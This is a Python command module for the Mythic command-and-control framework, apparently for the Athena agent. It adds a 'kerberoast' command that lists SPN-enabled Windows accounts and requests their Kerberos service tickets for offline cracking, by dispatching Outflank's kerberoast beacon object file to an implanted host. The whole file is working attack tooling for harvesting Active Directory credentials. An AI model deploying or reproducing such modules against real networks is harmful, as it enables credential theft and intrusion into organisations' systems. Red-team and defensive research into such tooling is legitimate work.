from mythic_container.MythicCommandBase import *
from ..athena_utils.bof_utilities import CoffCommandBase, generateWString
from ..athena_utils.cli_parser import parse_cli_arguments

class KerberoastArguments(TaskArguments):
    def __init__(self, command_line, **kwargs):
        super().__init__(command_line, **kwargs)
        self.args = [
            CommandParameter(
                name="action",
                type=ParameterType.ChooseOne,
                choices=["list", "list-no-aes", "roast", "roast-no-aes"],
                default_value="list",
                description="Action to perform [list, list-no-aes, roast, roast-no-aes]",
                parameter_group_info=[
                    ParameterGroupInfo(
                        ui_position=0,
                        required=True,
                        )
                ],
            ),
            CommandParameter(
                name="user",
                type=ParameterType.String,
                description="The user to roast or * for all",
                default_value="*",
                parameter_group_info=[
                    ParameterGroupInfo(
                        ui_position=1,
                        required=True,
                        )
                ],
            )
        ]

    async def parse_arguments(self):
        parse_cli_arguments(
            self,
            ("action", "user"),
            require_args=True,
            usage="kerberoast <list|list-no-aes|roast|roast-no-aes> [username]",
        )
    
    async def parse_dictionary(self, dictionary):
        self.load_args_from_dictionary(dictionary)



    

class KerberoastCommand(CoffCommandBase):
    cmd = "kerberoast"
    needs_admin = False
    help_cmd = """
List SPN enabled accounts:
    kerberoast list

List SPN enabled accounts without AES Encryption:
    kerberoast list-no-aes

Roast all SPN enabled accounts:
    kerberoast roast

Roast all SPN enabled accounts without AES Encryption:
    kerberoast roast-no-aes

Roast a specific SPN enabled account:
    kerberoast roast <username>

Credit: The Outflank team for the original BOF - https://github.com/outflanknl/C2-Tool-Collection
    """
    description = "Perform Kerberoasting against all (or specified) SPN enabled accounts."
    version = 1
    script_only = True
    supported_ui_features = ["T1558.003"]
    author = "Cornelis de Plaa (@Cn33liz)"
    argument_class = KerberoastArguments
    attackmapping = []
    attributes = CommandAttributes(
        supported_os=[SupportedOS.Windows],
        builtin=False,
        load_only=True
    )
    async def create_go_tasking(self, taskData: PTTaskMessageAllData) -> PTTaskCreateTaskingMessageResponse:
        action = (taskData.args.get_arg("action") or "").strip().lower()
        if action not in {"list", "list-no-aes", "roast", "roast-no-aes"}:
            raise ValueError(
                "Invalid action. Must be 'list', 'list-no-aes', 'roast', or 'roast-no-aes'."
            )
        user = taskData.args.get_arg("user")

        args_list = [generateWString(action)]
        if user:
            args_list.append(generateWString(user))

        return await self.dispatch_bof(
            taskData,
            "outflank_bofs/kerberoast",
            "kerberoast.{arch}.o",
            encoded_args=args_list,
        )


    async def process_response(self, task: PTTaskMessageAllData, response: any) -> PTTaskProcessResponseMessageResponse:
        pass
